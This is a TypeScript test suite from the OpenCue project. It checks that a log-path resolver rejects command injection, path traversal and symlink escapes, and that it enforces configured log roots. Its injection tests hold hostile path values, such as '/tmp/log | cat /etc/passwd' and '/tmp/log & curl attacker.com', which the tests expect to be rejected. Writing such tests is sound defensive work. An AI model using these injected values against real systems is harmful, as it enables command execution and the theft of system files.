/*
 * Copyright Contributors to the OpenCue Project
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *   http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */

import { resolveLogPath } from "../log_path";
import { promises as fs } from "fs";
import path from "path";
import os from "os";

describe("resolveLogPath - Command Injection Prevention", () => {
  let tempDir: string;
  let testLogFile: string;
  let originalEnv: string | undefined;

  beforeEach(async () => {
    // Create a temporary directory for test files
    tempDir = await fs.mkdtemp(path.join(os.tmpdir(), "log-path-test-"));
    testLogFile = path.join(tempDir, "test.log");
    await fs.writeFile(testLogFile, "test log content\n");
    
    // Save original env
    originalEnv = process.env.CUEWEB_LOG_ROOTS;
  });

  afterEach(async () => {
    // Clean up temp directory
    try {
      await fs.rm(tempDir, { recursive: true, force: true });
    } catch (error) {
      // Ignore cleanup errors
    }
    
    // Restore original env
    if (originalEnv === undefined) {
      delete process.env.CUEWEB_LOG_ROOTS;
    } else {
      process.env.CUEWEB_LOG_ROOTS = originalEnv;
    }
  });

  describe("Command injection attack prevention", () => {
    it("should reject path with shell command injection attempt using semicolon", async () => {
      const maliciousPath = "/dev/null;id;#";
      const result = await resolveLogPath(maliciousPath);
      
      expect(result.ok).toBe(false);
      if (!result.ok) {
        expect(result.status).toBe(404);
        expect(result.error).toBe("Log file not found");
      }
    });

    it("should reject path with command substitution using backticks", async () => {
      const maliciousPath = "/tmp/log`id`";
      const result = await resolveLogPath(maliciousPath);
      
      expect(result.ok).toBe(false);
      if (!result.ok) {
        expect(result.status).toBe(404);
      }
    });

    it("should reject path with command substitution using $()", async () => {
      const maliciousPath = "/tmp/log$(whoami)";
      const result = await resolveLogPath(maliciousPath);
      
      expect(result.ok).toBe(false);
      if (!result.ok) {
        expect(result.status).toBe(404);
      }
    });

    it("should reject path with pipe operator", async () => {
      const maliciousPath = "/tmp/log | cat /etc/passwd";
      const result = await resolveLogPath(maliciousPath);
      
      expect(result.ok).toBe(false);
      if (!result.ok) {
        expect(result.status).toBe(404);
      }
    });

    it("should reject path with ampersand for background execution", async () => {
      const maliciousPath = "/tmp/log & curl attacker.com";
      const result = await resolveLogPath(maliciousPath);
      
      expect(result.ok).toBe(false);
      if (!result.ok) {
        expect(result.status).toBe(404);
      }
    });

    it("should reject path with newline character", async () => {
      const maliciousPath = "/tmp/log\nid";
      const result = await resolveLogPath(maliciousPath);
      
      expect(result.ok).toBe(false);
      if (!result.ok) {
        expect(result.status).toBe(404);
      }
    });
  });

  describe("Path validation", () => {
    it("should reject null path", async () => {
      const result = await resolveLogPath(null);
      
      expect(result.ok).toBe(false);
      if (!result.ok) {
        expect(result.status).toBe(400);
        expect(result.error).toBe("Invalid 'path' parameter");
      }
    });

    it("should reject empty string path", async () => {
      const result = await resolveLogPath("");
      
      expect(result.ok).toBe(false);
      if (!result.ok) {
        expect(result.status).toBe(400);
        expect(result.error).toBe("Invalid 'path' parameter");
      }
    });

    it("should reject path with NUL byte", async () => {
      const maliciousPath = "/tmp/log\0.txt";
      const result = await resolveLogPath(maliciousPath);
      
      expect(result.ok).toBe(false);
      if (!result.ok) {
        expect(result.status).toBe(400);
        expect(result.error).toBe("Invalid 'path' parameter");
      }
    });

    it("should reject relative path", async () => {
      const result = await resolveLogPath("../etc/passwd");
      
      expect(result.ok).toBe(false);
      if (!result.ok) {
        expect(result.status).toBe(400);
        expect(result.error).toBe("Invalid 'path' parameter");
      }
    });

    it("should reject non-existent file", async () => {
      const nonExistentPath = path.join(tempDir, "nonexistent.log");
      const result = await resolveLogPath(nonExistentPath);
      
      expect(result.ok).toBe(false);
      if (!result.ok) {
        expect(result.status).toBe(404);
        expect(result.error).toBe("Log file not found");
      }
    });

    it("should reject directory path", async () => {
      const result = await resolveLogPath(tempDir);
      
      expect(result.ok).toBe(false);
      if (!result.ok) {
        expect(result.status).toBe(400);
        expect(result.error).toBe("Not a file");
      }
    });

    it("should accept valid absolute path to existing file", async () => {
      const result = await resolveLogPath(testLogFile);
      
      expect(result.ok).toBe(true);
      if (result.ok) {
        expect(result.realPath).toBeTruthy();
        expect(path.isAbsolute(result.realPath)).toBe(true);
      }
    });
  });

  describe("Allowlist enforcement (CUEWEB_LOG_ROOTS)", () => {
    it("should allow file within configured log root", async () => {
      process.env.CUEWEB_LOG_ROOTS = tempDir;
      
      const result = await resolveLogPath(testLogFile);
      
      expect(result.ok).toBe(true);
      if (result.ok) {
        expect(result.realPath).toBeTruthy();
      }
    });

    it("should reject file outside configured log root", async () => {
      const otherDir = await fs.mkdtemp(path.join(os.tmpdir(), "other-dir-"));
      const otherFile = path.join(otherDir, "other.log");
      await fs.writeFile(otherFile, "other content\n");
      
      try {
        process.env.CUEWEB_LOG_ROOTS = tempDir;
        
        const result = await resolveLogPath(otherFile);
        
        expect(result.ok).toBe(false);
        if (!result.ok) {
          expect(result.status).toBe(403);
          expect(result.error).toBe("Path is outside the allowed log roots");
        }
      } finally {
        await fs.rm(otherDir, { recursive: true, force: true });
      }
    });

    it("should support multiple colon-separated log roots", async () => {
      const otherDir = await fs.mkdtemp(path.join(os.tmpdir(), "other-dir-"));
      const otherFile = path.join(otherDir, "other.log");
      await fs.writeFile(otherFile, "other content\n");
      
      try {
        process.env.CUEWEB_LOG_ROOTS = `${tempDir}:${otherDir}`;
        
        const result1 = await resolveLogPath(testLogFile);
        expect(result1.ok).toBe(true);
        
        const result2 = await resolveLogPath(otherFile);
        expect(result2.ok).toBe(true);
      } finally {
        await fs.rm(otherDir, { recursive: true, force: true });
      }
    });

    it("should prevent path traversal outside allowlist using symlinks", async () => {
      const otherDir = await fs.mkdtemp(path.join(os.tmpdir(), "other-dir-"));
      const otherFile = path.join(otherDir, "secret.log");
      await fs.writeFile(otherFile, "secret content\n");
      
      const symlinkPath = path.join(tempDir, "link-to-secret");
      
      try {
        await fs.symlink(otherFile, symlinkPath);
        process.env.CUEWEB_LOG_ROOTS = tempDir;
        
        // The symlink resolves to a path outside the allowed root
        const result = await resolveLogPath(symlinkPath);
        
        expect(result.ok).toBe(false);
        if (!result.ok) {
          expect(result.status).toBe(403);
          expect(result.error).toBe("Path is outside the allowed log roots");
        }
      } finally {
        await fs.rm(otherDir, { recursive: true, force: true });
      }
    });

    it("should allow access when CUEWEB_LOG_ROOTS is not set", async () => {
      delete process.env.CUEWEB_LOG_ROOTS;
      
      const result = await resolveLogPath(testLogFile);
      
      expect(result.ok).toBe(true);
      if (result.ok) {
        expect(result.realPath).toBeTruthy();
      }
    });

    it("should handle whitespace in CUEWEB_LOG_ROOTS configuration", async () => {
      process.env.CUEWEB_LOG_ROOTS = `  ${tempDir}  `;
      
      const result = await resolveLogPath(testLogFile);
      
      expect(result.ok).toBe(true);
      if (result.ok) {
        expect(result.realPath).toBeTruthy();
      }
    });
  });

  describe("Path canonicalization", () => {
    it("should resolve symlinks to real path", async () => {
      const symlinkPath = path.join(tempDir, "symlink.log");
      await fs.symlink(testLogFile, symlinkPath);
      
      const result = await resolveLogPath(symlinkPath);
      
      expect(result.ok).toBe(true);
      if (result.ok) {
        // The real path should be the target, not the symlink
        const realTestPath = await fs.realpath(testLogFile);
        expect(result.realPath).toBe(realTestPath);
      }
    });

    it("should normalize paths with . and ..", async () => {
      const weirdPath = path.join(tempDir, ".", "subdir", "..", "test.log");
      
      const result = await resolveLogPath(weirdPath);
      
      expect(result.ok).toBe(true);
      if (result.ok) {
        expect(result.realPath).toBeTruthy();
      }
    });
  });
});
